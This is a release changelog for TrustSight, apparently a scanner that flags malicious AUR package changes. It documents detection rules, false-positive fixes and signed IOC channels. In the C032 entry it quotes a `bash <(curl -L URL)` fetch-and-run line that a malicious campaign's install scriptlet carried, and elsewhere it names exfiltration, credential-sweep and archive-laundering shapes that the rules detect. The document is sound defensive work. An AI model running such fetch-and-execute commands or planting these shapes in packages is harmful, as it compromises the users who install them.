- **T002 reads the domain, not the closing bracket (issue #50).** A maintainer written as `Name <user@domain>` was split at `@` directly, so T002 reported `lini.de>` and the domain ledger stored `lini.de>`. Lookup and storage agreed, which hid the bug until a clean domain arrived from another source. `maintainer_email.maintainer_domain` now parses the address first, and `normalize_domain` cleans both new writes and old rows; a one-shot migration collapses `domain>` and `domain (comment)` onto the bare host and keeps the earliest `first_seen`. The coverage ledger also gains a small T-series source: it seeds the key and domain ledgers, exercises T001, T002 and T003, and marks them measured instead of `cold_only`.

## [0.22.0] - 2026-10-19

### Added

- **G009 names a watchlisted maintainer.** A package whose maintainer is on the operator's hand-curated watchlist (`~/.config/trustsight/watchlist.json`, keyed by salted maintainer hash; `[thresholds] g009`) is reported as **G009 Watchlisted Maintainer** (INFO, weight 0), report-only. It is the sanctioned home for profile-page facts the RPC metadata never carries - registration date, "Inactive since", suspension state - so a human's judgement, "Inactive-since ~ Last Updated and Last Packager = Package Maintainer", is carried instead of guessed. The list is absent by default, so G009 is silent on a clean install.
- **G003 coordinated adoption escalates for a first-seen account sweeping dormant packages.** The MEDIUM signal rises to HIGH when the adopting account has no prior maintainer history and adopts at least two dormant packages; an established maintainer, or a sweep of active packages, stays MEDIUM. Tuned by `[thresholds] g003` (`novel_days`, `min_dormant`, `dormant_days`).
- **A dedicated IOC release channel.** IOC pairs move off the bulk `baseline-*` family onto their own `ioc-<date>` releases so a time-sensitive indicator set can be republished without a baseline cut. `trustsight ioc update` resolves the newest `ioc-*` release (or a feed's pinned `tag`, or `[baselines.ioc] tag`). The pairs no longer ship on `baseline-*` releases: a baseline family is the seed, the corpus and the inventory only, `build_release_baselines.py` writes IOC pairs only under `--ioc-only`, and an IOC fetch that cannot resolve an `ioc-*` release is refused rather than reaching for a baseline copy. A seed or corpus fetch still matches only `baseline-*`, so it can never be pointed at an `ioc-*` release. A new `ioc.yml` workflow publishes the pairs with `build_release_baselines.py --ioc-only`. See [Publishing Baselines](contributing/publishing-baselines.md#the-dedicated-ioc-channel).
- **A configurable baseline release channel.** A `[release]` section (`channel`, `key`) follows a baseline channel other than the shipped `emiliano-go/trustsight`, and `seed fetch`/`corpus fetch` take a `--channel owner/repo` override for one run. A non-official channel is verified against its own pinned ed25519 key (64 hex or a key file) and warns on every import that you are trusting that publisher; a non-official channel with no `key` is refused rather than verified against the official key.
- **A once-a-command pending notice for baselines and IOCs.** Like the version notice, `trustsight` warns on stderr when a followed channel offers a `baseline-*` or `ioc-*` release the operator has not pulled yet, and stops once the pull is recorded. It is silent offline, never prompts, and is disabled with `TRUSTSIGHT_NO_PENDING_CHECK` (or the master `TRUSTSIGHT_NO_UPDATE_CHECK`).
- **The watcher can pull data on its own.** `full-aur --watch --auto-pull-baselines --auto-pull-iocs` checks the followed channels after each cycle and pulls and imports a newer baseline seed and/or IOC feed, verified the same way the manual commands verify them. Off by default, and refused without `--watch`.
- **Federation feeds for `ioc update`.** A feed whose `url` is not a release channel is now treated as a publisher's signed directory (`manifest.json` + `iocs.jsonl`), verified against the feed's own pinned `key`, instead of being refused as unimplemented.
- **Permanent rule identity, and the registry as the source of rule metadata.** `registry_uids.json` assigns an opaque uid per catalog id (append-only, never reused) and `registry.resolve` joins any current or former id through the rename and retirement tables; findings carry `rule_uid` beside `rule_id` on the report body, the API body and the ntfy payload, so a stored artifact stays joinable to its rule however the display id is later renamed. `registry_meta.json`, keyed by each section's permanent uid, holds the display name and the Severity/Category bullets, and the reference pages and the catalog are rendered from the per-section sources under `docs_src/` by `build_rules_index.py`, so the docs cannot describe a rule the analyser no longer has and a display-id rename is one registry edit; `tests/test_rule_metadata.py` closes the loop from the emitter side (it surfaced two drifts, C014 documented only MEDIUM and H017 only HIGH) and `tests/test_generated_docs.py` fails a rule added without regenerating the pages. `trustsight rules` lists every rule's uid, category and status in the shared series-major order, with `--category SLUG` and `--json` (which carries the aliases a rule was renamed from).
- **G008, T006 and T007.** **G008 First-Seen Account Adoption Burst** (HIGH) is G003's DB-backed counterpart: an account with no prior maintainer history that adopts many dormant packages at once. **T006 Metadata-Git Divergence** (MEDIUM) flags the AUR `LastModified` running ahead of the git tip commit date; **T007 Packager Not In History** (INFO, weight 0) records a packager who appears in no retained commit message.
- **The Upstream Release Integrity rules (U007-U010) and the W011/W012 boundaries.** The U-series reads what a recipe declares about upstream, never upstream itself. U007 (CI exfil shape, MEDIUM) and U008 (git-history credential sweep, MEDIUM) match the signed `upstream_repo` IOC baseline against a recipe's declared `url=` forge, so the workflow content is never fetched; U009 (LOW, weight 0) records a new committed `.github/workflows/*` path; U010 (MEDIUM) flags a gained `source=()` entry the public cannot inspect (SSH, `file://`, a private-network literal or an embedded credential), amplified when `validpgpkeys` is absent and standing down where C020 or C023 already own the shape. W011 (Upstream Content Not Read) marks that a forge upstream was declared but not read, and W012 (Federation Not Consulted) marks a cold `upstream_repo` channel, both INFO and weight 0.
- **The Contact Ledger and G010.** The ledger is an append-only, cycle-versioned record of the hosts, maintainer accounts, file kinds and upstream dependencies each package is first seen with, reported as a weight-0 "First contact" panel on every surface (review, inspect, API, JSON); a cold replay (`contacts.enabled=false`) renders a standing `contact_ledger_unavailable` note instead of an empty panel. G010 (Shared First-Seen Host, INFO, weight 0) is G001 with the novelty join, so a host the corpus has not met before counts and five packages sharing one first-seen host read as distribution infrastructure, not the AUR being the AUR; neither scores nor gates.
- **M006 and the Spec-B immune-import residue.** A campaign class that re-arms faster than `[alerts] campaign_min_reactivation_observations` allows is still refreshed, but the churn is reported as **M006** on the correlation cycle's log rather than attached to any package's cofire health; the three campaign columns (`activation_count`, `first/last_activated_at_obs`) do not attach to a package, so a re-arming class can no longer prime a campaign. Expired overrides and the corroborated-suppression marker render in all four terminal renderers, with the parity and immune gates pinning both strings, and G007 is weight 0 and report-only. The rule reference also splits into the Rule System and Rule Nature tabs, one Nature page per category (origin and meaning), each cross-linked to its per-series pages.

### Fixed

- **A `release` event no longer publishes a `:latest` Docker image for a baseline/IOC tag.** The container publish job skipped non-version release tags so a data release does not rebuild the image; the watcher compose file also sets `pull_policy: always`, so an existing local `:latest` is re-pulled instead of silently reused.
- **Three false positives the live feed surfaced (H065, H081, R054).** H065 read the `::` that separates a makepkg array element's two halves (`source_x86_64=("${pkgname}-x86_64"::"${url}"`) as a reconstructed hidden word, so the partial-quote arms now require an alphanumeric inside the quotes; H081 compared an arch-parameterised execution (`./${pkgname}-${CARCH}`) against a literally declared source (`"${pkgname}-x86_64"`) as two different strings, so a variable now wildcards the declared-source set exactly as it already wildcards the committed set; R054 read a `sudo tee` sysctl line printed inside an advisory heredoc as a persistence write, so R054 joins R052 in the printed-heredoc stand-down.
- **Four more false positives the live feed surfaced (H017, H058, NOVELTY, SOURCE_BUCKET).** H017 read the `eval` inside a tool's `--eval` flag as the shell builtin, so the hook-execution token now cannot start with a word character or a hyphen. H058 treated a maintainer's own established batch cadence as a surge, so it stands down when the batch is no larger than one already shipped. A first-seen URL on an official project host (`eddylab.org` for hmmer) was reported as a new endpoint, so NOVELTY records it without scoring it, and the host now classifies as `official`, so SOURCE_BUCKET does not charge HMMER's own source URL.
- **The shipped default baseline tag advances to `baseline-2026-10-18`.** A freshly rebuilt seed (185,906 normalised source URLs, 215,519 dependency names, 36,912 hashed maintainers) is published as the `[seed] baseline_tag` fallback, so a client that cannot reach the releases API still fetches a current seed rather than the September one.
- **The release-channel paths no longer fail open on a bad key or config.** A federation feed's `key` was read only as a key *file*, so a documented 64-hex key failed with `ENOENT` on a file named like the digest; it now routes through the same parser a `[release] key` does, hex or path. A non-official `--channel` with no pinned key is refused before any network I/O instead of after a download, so the message is "pin the key" rather than a misleading "no asset is reachable". A `config.toml` that fails to parse now warns that any `[release]` channel or key is being ignored, instead of silently falling back to the official channel. The auto-pull baseline notice names the resolved tag rather than `latest`.
- **A false `ruleset_drifted` for the generated-pattern rules.** `drifted_shipped_rules` compared the `pattern` of R046/R047, whose patterns are regenerated from config before matching, so a config-synced install reported drift; it now skips them and registers their superseded spellings, so `config sync-rules --update` repairs the stored text and `review` names un-repairable drift rather than "already up to date".
- **The IOC baseline builder preserves an `upstream_repo` entry's `shape`.** `_normalise_entries` dropped the `shape` field (`exfil` or `history_sweep`) for an `upstream_repo` row, so every baseline-built row defaulted to U007 in the analyser; the field is now carried through the signed artifact.
- **X002 reads command variables from the whole recipe.** X002 resolved a command-name variable from the diff lines alone, so a variable defined outside every hunk (an unchanged `local _pip="$srcdir/venv/bin/pip"` that a later hunk's command uses) read as unresolvable and X002 fired CRITICAL on an ordinary recipe; the whole recipe's assignments now seed the diff's, so a name the diff carries still wins but an unchanged definition is visible.
- **H059 lowercases repo-path tokens.** The tokens were kept as spelled (`GTAIV`, `Colloid-icon-theme`) while the package name is lowercased before the overlap test, so a package whose repo carried capitals never matched its own repo and H059 called it divergent; the token is lowered to match `_package_stem`.
- **Hunk-boundary leaks in C014, D001 and X014, and the recalculated distribution.** C014 drops an array whose closer is outside its side's projection before diffing; D001 sets the field from a hunk header naming an array opener and never reads a `name::url` rename as a package name; X014 drops `filter` from the path-shaped flag arm (pnpm/yarn `--filter` selects packages, it does not name a program). Classifying `files.pythonhosted.org` and the CEF host as official project hosts also removes SOURCE_BUCKET/C011 weight from 96 benign diffs, and the published distribution is recalculated: zero-rate 71.2 → 72.3%, benign p95 35 → 30, flag rate 7.2 → 7.1%, trigger rate 32.7 → 31.2%, separation margin 25 → 30.
- **The W011/W012 boundaries degrade instead of failing the run.** Odd config shapes (`baselines: None`, a non-mapping `ioc` section, a non-dict config), a non-iterable `matches` injection and an unreachable store now degrade to a cold federation channel or a miss instead of raising through the analysis.
- **The watcher container can sync its ruleset at startup.** The compose file and the `docker run` example mounted the config directory read-only, so the startup sync failed open with `ruleset sync skipped: Permission denied` and the watcher kept the rules the volume was created with; the mount is writable now, and a read-only mount is documented as keeping the volume's rules and logging the skipped sync.
- **The builder's user site is kept out of `check()`.** A stale `pip install --user` pygit2 in `~/.local` shadowed the system python-pygit2 for the `--system-site-packages` venv `check()` creates, so the suite tested the builder's home install and a pre-1.20 pygit2 there aborted the build; `PYTHONNOUSERSITE=1` makes the check test the system packages the PKGBUILD declares. `pkgrel` 2.

## [0.21.0] - 2026-10-18

### Added

- **X034 archival-laundering crossfire.** A fetch through an archival host whose path embeds a second URL - the `web.archive.org` → real host hop both October 2026 typosquat waves used to hide their payload origin - is the indirection itself, so the rule is execution-scoped and stands down on a plain `curl`/`wget` fetch to a shell. See [In the Wild](reports/in-the-wild.md).
- **C032 top-level scriptlet execution.** `pacman` sources an `.install` on every operation, so a bare top-level line runs as root on each install, yet `H017`/`C016` scope to hook bodies and the scope map omits top-level lines. The rule parses the committed scriptlet, stands down on an unparseable partial read, and matches command-position execution outside every function. The yay-campaign `.install` carried `bash <(curl -L URL)` at the top level, which nothing read.
- **H090 reads the process-substitution carrier.** Its committed-carrier pattern was pipe-keyed, so a `bash <(curl ...)` process substitution in a manifest scan scored zero; two arms now reuse H075's group-free process-substitution patterns.
- **The U-series is documented** in the README pipeline, the rule-nature taxonomy and the evidence-category table, where the dependency-manifest rules sit at L3.
- **In-the-wild incident reports have their own section.** The record of incidents whose diffs the watcher raised moves out of Explanation into a top-level **Reports** section, indexed by [In the Wild](reports/in-the-wild.md), with one dated report per campaign so the index stays a map and each campaign keeps its own page.

### Changed

- **A FATAL finding contributes no weight.** `severity_weights.FATAL = 0`: the label carries the severity, and the arithmetic score no longer inflates on a parser refusal or an IOC-class finding. The refusal tier still notifies regardless of score, reported outside the arithmetic like an IOC hit.
- **Rebaselined.** The printed-text and re-exec stand-downs drop four benign figures: zero-rate 70.7 → 71.2, flag rate 7.8 → 7.2, 20-point percentile 92.2 → 92.8, trigger rate 33.1 → 32.7. Benign p95 (35), malicious p5 (60) and the separation are unchanged; 18/18 gates pass.
- **The corpus builder commits once per package, not once per writer.** Persisting a single package ran eight to twelve `commit()` calls, each a WAL append and each one a candidate for the default autocheckpoint to copy pages back, and on an encrypted volume that churn - not the analysis - dominated a full-AUR drain. A `write_batch` scope now defers the inner commits and writes the package as one transaction (rolled back as one on error); the writer connection defers its autocheckpoint to ~40 MB and caps the file with `journal_size_limit`; the end-of-cycle checkpoint is `PASSIVE` rather than an exclusive `TRUNCATE`; and the always-observed signing-key and maintainer-domain ledgers prune only when an insert actually added a row. Measured on a package-shaped write set: 8x fewer commits.
- **The corpus fetcher drains through the GitHub AUR mirror.** The AUR's cgit snapshot endpoint rate-limits and, in practice, was returning empty bodies under a full bootstrap, holding the drain to about one package per second. A snapshot is now tried from the read-only GitHub AUR mirror (`codeload.github.com`, one branch per package, the same tip tree) first, with the cgit endpoint kept as the fallback so a package the mirror no longer carries still resolves. Rate limiting is per host, so the mirror is not throttled to the AUR's ~5 requests/second cap, and the fetch-worker default rises from 5 to 16.

### Fixed

- **Printed advisory text is not executed.** Ten 2026-10-18 live-feed alerts scored printed text as commands. `R001`/`R002`/`R003`/`R045` stand down on a pure printer line (`echo`/`printf`); `C016` masks printed heredocs, unwraps a literal `sh -c '<lit>'` wrapper and dedupes one effective body per file; `H017` strips a literal re-exec opener and scans the inner body; `H035` blanks quoted literals on a printer line; `X002` skips printed heredoc bodies; `C022` downgrades only when a strictly weaker array remains; `X033` treats a `bun`/`deno` subcommand as a non-file; `cli/lint` applies the same `C016` unwrap.
- **A repeated-character checksum is a placeholder, not a pin (H083).** A digest of a single repeated character matches no real download, so treating it as a pin made H083 silent and reopened the replay corpus. A one-distinct-character digest is now handled like `SKIP` (unpinned); a real digest still pins and stays silent. Replay: 6299/6299 closed, 0 open.
- **The watcher's false positives.** Dead-hook, heredoc and message-continuation stand-downs, and the alert document now carries `tool_version`.
- **Legacy `pypi.python.org` is a canonical Python host**, so a source there is not a divergence.
- **A signed corpus baseline imports into a fresh database.** The observation section carried each `source_urls` row's builder-local `first_seen_package_id`, a foreign key into a `packages` row the artifact does not ship, so importing the corpus on a fresh install failed with `FOREIGN KEY constraint failed`. The id is not portable across databases: the exporter now writes the sentinel, and the importer coerces an older artifact's id to it rather than trusting it.

## [0.20.2] - 2026-10-15

### Added

- **The watcher posts every alert to the TrustSight feed, independently of ntfy.** A second sink (`TRUSTSIGHT_FEED_URL`, or `[notify] feed`) carries the same document the human channel gets, signed with Ed25519 over `webhook-id.webhook-timestamp.raw_body` (`TRUSTSIGHT_FEED_KEY`, base64 PKCS#8; `TRUSTSIGHT_FEED_KEY_ID` names it). The feed holds only the public key and ingests the document directly on `POST /api/ingest`, so it no longer polls ntfy. ntfy and the feed fail independently; with no key the feed sink is skipped. The contract artifact carries the ingest request shape.

### Fixed

- **The watch banner names the effective webhook.** It read only `[notify] webhook`, so a watcher started with `--notify` printed "alert webhook: none" while it was delivering every alert.
- **The alive beat is sent on every cycle that raised no alert**, not once a day, so silence on the channel unambiguously means the watcher is dead rather than quiet.

## [0.20.1] - 2026-10-15

### Added

- **The watcher syncs its ruleset at startup.** `full-aur --watch` runs `config sync-rules --update` once at startup: it adds missing rules, repairs a drifted `match_target`/`severity`/`category`/`scope` and a superseded shipped pattern, never touches a pattern the user edited, logs what it changed, and fails open. `TRUSTSIGHT_NO_SYNC_RULES` opts out. An unattended watcher no longer analyses with a stale `rules.toml`; the watcher container had drifted on `R152.scope`, so every analysis carried a `COVERAGE` gap.

### Fixed

- **`sync-rules` keeps a custom pattern even when another field drifted.** It replaced the whole `[[rules]]` block to fix a `match_target` drift, which discarded a pattern the user had edited; a rule whose pattern is no longer the shipped one is now skipped entirely.
- **X002 no longer fires on a non-ASCII message.** The confusable-character shape required only a confusable character, so a CJK install-hook message (`首次使用需扫码登录`) fired CRITICAL; it now also requires an ASCII name character, so only a word that impersonates a command name matches.
- **C017 no longer fires on a redirect inside a hook message.** A redirect spelled inside a quoted string (`echo "append 'export X >> ~/.bashrc'"`) is text, not a write; the raw-target scan now skips quoted spans.
- **C004 no longer fires on an arch-scoped checksum split.** A generic `sha256sums` replaced by `sha256sums_<arch>` arrays is a layout refactor; when the per-arch hashes differ the exemption did not apply, so the rule now recognises the split rather than only a hash moved verbatim.

## [0.20.0] - 2026-10-15

### Added

- **Campaign alert mode, and the three rules that arm it.** The G-series gains **G005 Impersonation Campaign** (one maintainer publishing many name-clones of popular packages), **G006 Neighborhood Under Campaign Alert** (weight 0) and **G007 Campaign Corroboration** (weight 0). A corroborated cluster primes a bounded **campaign state** (`db/_campaigns.py`) that expires on an *observation* clock, not wall-clock time, so expiry is structural and reproducible rather than a cleanup job. Campaign scope is **typed** (`package_names`, `hosts`, `targets`, `dependencies`), so a package name is never compared against a host. See [Campaign Alert Mode](explanation/detection-and-evidence.md).
- **Licensed severity escalation.** A rule may declare `escalates_when`; a fired licensor raises its severity **one notch** - never to FATAL, never chained - and the finding records which rules licensed it. A rule that expects a licensor and gets none is reported as a tool-health note, weight 0. See [Escalation Licensing](explanation/scoring-and-verdicts.md).
- **An isolated git worker.** Every libgit2 operation moves into a bounded child process (`sandbox/git_worker.py`, `sandbox/git_client.py`), launched `-I` with a minimal environment and fixed `RLIMIT_*` plus `PR_SET_NO_NEW_PRIVS`. The parent never calls libgit2, so a memory-safety defect in libgit2 (or its bundled pack/delta code) exhausts the bounded child instead of the analysis. A limit that fails to apply is reported to the parent (`degraded`) rather than swallowed. This is a **resource-bounded subprocess boundary, not an OS sandbox** (no separate UID, network namespace or seccomp).
- **Dependency manifests committed beside a recipe.** The U-series reads committed `Cargo.toml`, `package.json`, `go.mod`, `pyproject.toml` and companions for new dependency sources and registry redirects, without fetching or extracting the referenced archives. Byte caps, safe YAML loading and constrained XML handling bound the parse.
- **The watcher's alert document carries located findings.** Each `over_threshold` entry now names the rule, file, line, severity and rendered reason of every finding that fired, weight-bearing or not, so a notification says *where* a rule matched instead of only that it did.
- **A cross-surface contract artifact.** `python -m trustsight.contract --emit` writes `contract/contract.json` - the rule ids, pseudo-rule ids, severity and coverage-gap vocabularies, a representative alert payload and report body - so the feed and the harness can test against a real core output without importing core. `--check` and a test keep it regenerating byte-for-byte.
- **Expected co-fire pairs reach the tool-health channel**, so a rule that usually travels with a partner and fired alone is visible as an instrument observation.
- **A named, logging watcher container.** `docker-compose.watcher.yml` runs the watcher as `trustsight-watch` with `restart: unless-stopped` and rotated logs, and the image is unbuffered (`PYTHONUNBUFFERED=1`, `PYTHONFAULTHANDLER=1`) so `docker logs` shows output as it is written. A watch opens with a banner naming the build, the database path, the interval and whether an alert webhook is configured; `TRUSTSIGHT_LOG_LEVEL` and `TRUSTSIGHT_LOG_TIMESTAMPS` tune the log.
- **A once-a-command newer-release notice.** Before every command runs, TrustSight checks the latest published release tag against the running version and warns - with an abort option that prints the update command - so an install a version behind does not silently miss a detection. The lookup is a read-only release tag from the declared release host, cached for a few hours (so the notice shows every command without a request every command), skipped under `TRUSTSIGHT_OFFLINE` or `TRUSTSIGHT_NO_UPDATE_CHECK`, and never runs for `--help`/`--version`. In a pipeline it warns on stderr without prompting, so JSON output stays clean and nothing blocks on a keypress.

### Security

- **libgit2 stays behind the sandbox**, and the dependency floor is raised: `pygit2>=1.20.0` pins a libgit2 with the delta result-size allocation fix (CVE-2026-53585). The AUR `PKGBUILD` carries the same floor, and a test asserts the project and package metadata agree on every floor.
- **Every child process gets a minimal environment**, so no inherited loader-injection variable (`PYTHONPATH`, `LD_PRELOAD`, ...) reaches a worker.

### Changed

- **The internal module split.** `pipeline`, `structural`, `delivery`, `crossfire`, `config`, `db`, `api`, `differ`, `rules`, `cli.inspect` and `manifests` are split into packages, and `security_gates`/`calibration_gates` into gate packages. Behaviour-preserving: no rule id, severity, weight or finding text changes.
- **The watcher's alerting bar is the measured benign p95 (35)**, not 30. The comparison is `score > bar`, so a package alerts on 36+. The code comment, the CLI help and the reference docs no longer call 30 the p95.
- **False-positive reduction, re-baselined.** Four rules were tuned against the watcher's false positives and the score distribution was re-measured across the locked corpus in the same change. `H058` raises its thresholds (`z_score` 2.0 → 3.0, `min_history_cycles` 3 → 4) so a bulk packager's ordinary cadence is not read as a deviation; `H017` splits its high and low arms (fetch or dynamic execution stays HIGH; service enable, account change, sudoers and setuid bit become MEDIUM, still reported); `D001` drops HIGH → MEDIUM (a "never observed in the AUR" name is a history-derived prior, not a high-severity finding); and `G003` joins a maintainer's adopted packages only when they are **unrelated** (the records now carry each package's source repositories; a shared-repo family is H052's shape). The benign flag rate moves 9.7% → 9.6% and the 20-point percentile 90.3 → 90.4; the separation gate is unchanged (benign p95 35 < malicious p5 60), and the labelled attacks are unchanged. `tests/fixtures/baseline.json` is regenerated to the 0.19.0 measurement.

### Fixed

- **G006 never fired.** `_campaign_identity` stored package members as the campaign scope while the neighbourhood check compared it against gained hosts - a host never equals a package name - so G006 was dead for *every* campaign kind, not only G005. The scope is typed now and each rule matches the kind of value it names.
- **G005 no longer invents a campaign.** Packages with no maintainer were pooled into one "one submitter" group; an empty maintainer is not evidence that unrelated ownerless clones share an operator, so they stay individual `H029` findings.
- **G007 no longer adds score.** Its bonus measured scope *breadth* (`len(scope)`), not corroboration, and the calibration corpus carries no active campaign, so the added points were never measured against the benign false-positive rate. It is an attributed `INFO` finding at weight 0 until campaign-window calibration exists.
- **A concurrent `seed fetch` and a corpus cycle no longer collide on `database is locked`.** The connection's busy timeout rises from 5 s to 30 s, and read-only connections get one too, so a scheduled seed refresh overlapping the watcher waits for the write instead of failing; `TRUSTSIGHT_SQLITE_BUSY_TIMEOUT` overrides the value.
- **A campaign cap refusal is reported**, not silent: `_activate_campaigns` returns the refused ids and the cycle logs them.
- **Malformed campaign, clock, override, lint and finding input is refused** rather than raising through the analysis.
- **Parser refusals no longer inflate a score.** `X026`/`X027` are capped at `MEDIUM` (30 combined, below the 35 alert bar): a legitimate complex recipe the tokenizer cannot resolve no longer scores like a compromise. To keep a refusal alert-worthy and avoid a parser-evasion blind spot, the watcher gained a **refusal tier** - packages with `X026`/`X027` notify regardless of score, reported outside the arithmetic like IOC hits.
- **C005/C011 stop firing on a project's own host.** A source on the declared `url=`'s registered domain is trusted (`declared_upstream`), and a project's distribution CDN on a different domain is exempted through `[source_host_divergence] allow`.
- **C004 tolerates an arch-split checksum layout.** A hash moved from `sha256sums` to `sha256sums_<arch>` is a refactor, not a removal; C004 fires only when the hash is gone from the whole recipe.
- **D002 no longer calls an established package a typosquat.** A dependency name that is itself a real package (`tlottie` beside `rlottie`) is a naming coincidence, not impersonation.
- **H001 recognises a VCS source outside the hunk.** A `-git` package bumping only its `pkgver` no longer reports an unjustified `SKIP`; the justification is read from the head recipe, not the diff alone.
- **G001 ignores ubiquitous hosts.** A shared `github.com` (a trusted forge) is not a shared-CDN campaign; G001 joins only on a host the set did not already reach through ordinary sources.
- **G-series clusters no longer inflate member scores.** `G001`-`G004` keep their alert and campaign state, but membership is not, by itself, evidence against each member; `G005` (impersonation) still scores.
- **`full-aur --watch` keeps the replay origin**, so a caught-up backfill stays on the live delta path.
- **A one-member "cluster" is not a campaign.** `campaign_cluster` keeps only G-series clusters of two or more members and drops `G006` (bounded neighbourhood context), so a bulk sweep of `H061` dependency hubs - one member each, naming the ecosystem's most depended-on packages - can no longer read as hundreds of "campaign cluster(s)".
- **Weight-0 context cluster findings** (`H057`/`H060`/`H061`/`G006`) no longer manufacture "new alert(s)". A lapsed campaign is reported once, and campaign state read from an uninitialised database is treated as empty.

## [0.19.0] - 2026-10-12

### Added

- **`ChangeDelta` carries the whole change.** The delta now records the raw `provides`/`replaces`/`conflicts` changes, a normalised view of added dependencies (version constraints, `optdepends` descriptions and unresolved entries removed), and the checksum-parity facts `H091` reads. `H030`, `H063`, `H064`, `H091` and the D-series read this one object instead of each re-extracting, so the change summary and the rules cannot disagree. No finding on the locked corpus moved.
- **The H-series intake is frozen, and the merger audit is measured.** H is the catch-all series - any behavioural heuristic that is not a regex, structural or graph rule lands here - so the id space had grown to overlapping, partly corpus-dependent detections. The reduction plan is to merge rules that co-fire and shrink the live surface to a 55-65 band, so while that is pending **no new H id is accepted**: a new detection must be an instance of an existing H family, or filed in the series that fits its mechanism (`T` for history-backed rules). `tests/test_h_reduction.py` and two security gates enforce it. The residue gate **reports** the live count against the ceiling but fails **only when an id slips past the freeze**, never merely for being above the target band: retiring an id deletes a detection, so a high count is a prompt, not a verdict. `scripts/h_reduction_audit.py` measured every candidate pair's co-fire over the corpus, the fixtures and the history cycles; the strongest pairs are strict subsets (`H026` in `H044`) or describe different mismatches (`H053` host vs `H059` repo path), so nothing merged and the retirement map stays empty. The mechanism ships ready; the map is a data change no evidence yet supports. See [Reducing the H-Series](explanation/detection-and-evidence.md).
- **A replayable history corpus.** `tests/fixtures/history_corpus.py` and the history replay are a committed set of metadata cycles that exercise the observation-history rules the stateless corpus never fires (H026/H044, H045/H073, H052/H053/H055/H059/H073/H074), run whole in the calibration job. `scripts/h_reduction_audit.py` measures the candidate merges across the corpus, the fixtures and these cycles: the pairs that co-fire most are either strict subsets or describe different mismatches, so none merged.
- **Eleven H ids stay as documentation anchors.** H005-H014 and H028 emit nothing and exist only so their reference links resolve. They are excluded from the live count, which the gate reports as 92 of 103 catalogued rules.
- **Temporal and edge engines.** The 16 history-backed temporal rules and the 14 traversal rules are consolidated in `full_aur/temporal_engine.py` and `analysis/edges.py`, with each rule's id, severity and finding text unchanged and a byte-identical corpus replay.
- **Indexed corpus views, the verify lane, and IOC federation.** Three indexed views back the correlation feed, so it reads one pass instead of a query per package. `trustsight full-aur verify` is the batch L9 lane, off by default and reporting `l9_unavailable` without a sandbox. `ioc update --federation URL --publisher-key KEY.pem` fetches a publisher's signed indicators and verifies them against the pinned key before import (hashes only).
- **Smaller gaps closed.** `C014` gains its isolated-insertion case; `trustsight lint` reports array ordering and runs the diff-free `H076`/`H091`; `X030` no longer fires on octal-encoded benign paths; `X028` gains a real two-commit fixture; `C029` and `C030` ship as INFO; `C021` splits `checkdepends` (HIGH) from `optdepends` (MEDIUM); and `R057` covers `NODE_TLS_REJECT_UNAUTHORIZED=0`. On the report side, the verdict reads the boundary view, the calibration report gains an S-series last-fired ledger and the benign min-layer-cut, `M002`/`M003` move the band one step, `M004` co-fire health reaches the harness, `G003` joins on temporal adoption, and `W008` reports the unresolved-construct boundary behind `X026`/`X027`.
- **Accepted deviations.** Recorded so they read as decisions: the cluster-rate gate keeps the union bound (a cluster fires on pairs, so one silent member must not fail it); the change-summary dependency entry stays the normalised view; the hunk-mismatch gap stays named `partial_hunk`; and the ruleset age-drift check uses ruleset-generation markers, not file mtime.
- **A-series artifact inspection and the L9 build lane.** The optional build lane ships as `trustsight verify-build` and `TrustSight.verify_build()`, off by default (`[verify] enabled`). The static core never executes package code; with the lane disabled or the container unavailable the result is `l9_unavailable`, a weight-0 boundary. `analysis/artifact.py` inspects a supplied manifest for **A001 Setuid**, **A002 Undeclared Unit**, **A003 Library Outside Depends**, **A004 Install Hook Diverges** and **A005 Unusual Artifact Mode**. L9 evidence is never blended into the static score. New `artifact` category and reference page.
- **Harness layer telemetry.** `trustsight.layers` gains `layers_traversed` (the layers an attempt passed and the one that stopped it, or every layer for a bypass) and `minimum_layer_cut`, and the harness records both per attempt.
- **The indicator tier is a first-class category.** `docs/reference/rules/indicator.md` files `H056` under Indicators (id unchanged). The report gains a top-level `indicators` array mirroring `ioc_matches`, which stays. The IOC federation transport is documented as shipped, with its cadence. No new detection.
- **G-series cross-package correlation.** Runs once at cycle end over recent analyses, never per package: **G001 Shared Gained Host** (HIGH), **G002 Shared Added Literal** (HIGH, content never printed) and **G003 Coordinated Adoption** (MEDIUM). Wired into the full-AUR sweep from the source-host timeline, maintainer changes and the added-literal view; one finding names the members, so a campaign is one alert. New `correlation` category.
- **T-series temporal novelty.** Two new ecosystem ledgers back **T001 Signing-Key Novelty** (HIGH) and **T002 Maintainer Domain Novelty** (MEDIUM). Both stay silent on a cold index, and the index is recorded on the `--record` corpus path.
- **E-series entropy rules.** The statistical twin of the X-series: **E001 Added-Text Compression Ratio**, **E002 Encoded-Alphabet Fraction** and **E003 Identifier Entropy**. Suspicion only, never a verdict, never FATAL. Every threshold ships empty, so the series stays silent until set from a measurement. New `entropy` category.
- **M-series meta rules.** Predicates over the finished finding set: **M001 Claim Contradicted By Structure** (HIGH), **M002 Weak Signal Across Layers** and **M003 Composition Not Owned Elsewhere** (both weight-0). M never lowers a score. New `meta` category.
- **The verdict names the fired evidence categories.** A verdict with scored findings now lists the categories that caught them (`Evidence categories fired: L3 (Payload signature), L4 (Evasion shape).`) before the review direction. Clean packages are unchanged, and the per-layer profile stays in the report's `layers` object.
- **Directional source divergence.** `source_divergence()` compares the `PKGBUILD` and committed `.SRCINFO` source arrays in both directions. A source the PKGBUILD fetches that `.SRCINFO` never names fires **H103 HIGH** (the executable/metadata split); one only `.SRCINFO` names is stale metadata and fires **H103 INFO**. Variables are skipped.
- **A D-rule abstention is reported.** When D001/D002 stand down because the dependency corpus is unseeded, the abstention is now **W007 Dependency Novelty Declined For Insufficient Observations**, a weight-0, always-shown boundary naming the rules and the observation count. Silent when the corpus is populated or nothing was added.
- **Ruleset age-drift prompt.** `rules.toml` carries a `ruleset-version` marker. `status` shows a one-time `config sync-rules` suggestion when the local ruleset is a generation behind, at most once per shipped generation and suppressed when a drift note already shows. The JSON status body gains `ruleset_age_drift`.
- **One analysis-boundary object.** `trustsight.boundaries` unifies the coverage-gap list and the weight-0 W findings: `AnalysisBoundary` carries the shared `kind`, the gap id and the W rule. The report gains a top-level `boundaries` array (`forbids_clean` per entry), and `forbids_clean(boundaries)` equals `bool(coverage_gaps)` by construction. The old `coverage_gaps` and W findings stay for one release.
